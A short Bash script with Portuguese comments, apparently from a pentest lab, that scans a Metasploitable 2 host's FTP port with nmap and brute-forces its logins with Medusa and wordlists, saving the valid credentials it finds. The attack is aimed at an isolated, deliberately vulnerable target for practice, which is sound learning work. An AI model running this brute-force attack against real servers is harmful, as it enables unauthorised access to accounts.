#!/bin/bash
# =============================================================================
# ftp_bruteforce.sh
# -----------------------------------------------------------------------------
# Força bruta em FTP (vsftpd) rodando no Metasploitable 2, usando Medusa.
# Ambiente: rede host-only isolada entre Kali Linux (atacante) e
# Metasploitable 2 (alvo vulnerável).
# =============================================================================

TARGET_IP="192.168.56.102"
USERLIST="../wordlists/usernames.txt"
PASSLIST="../wordlists/passwords.txt"

# 1) Reconhecimento: confirmar que a porta 21/FTP está aberta
nmap -p 21 -sV "$TARGET_IP"

# 2) Ataque de força bruta em FTP com Medusa
medusa -h "$TARGET_IP" \
  -U "$USERLIST" \
  -P "$PASSLIST" \
  -M ftp \
  -t 5 \
  -O resultados_ftp.txt

# -t : número de threads/tentativas simultâneas
# -O : salva usuário/senha válidos encontrados em arquivo

# 3) Validação do acesso encontrado
# ftp "$TARGET_IP"
# (login manual com a credencial reportada por Medusa para confirmar o acesso)
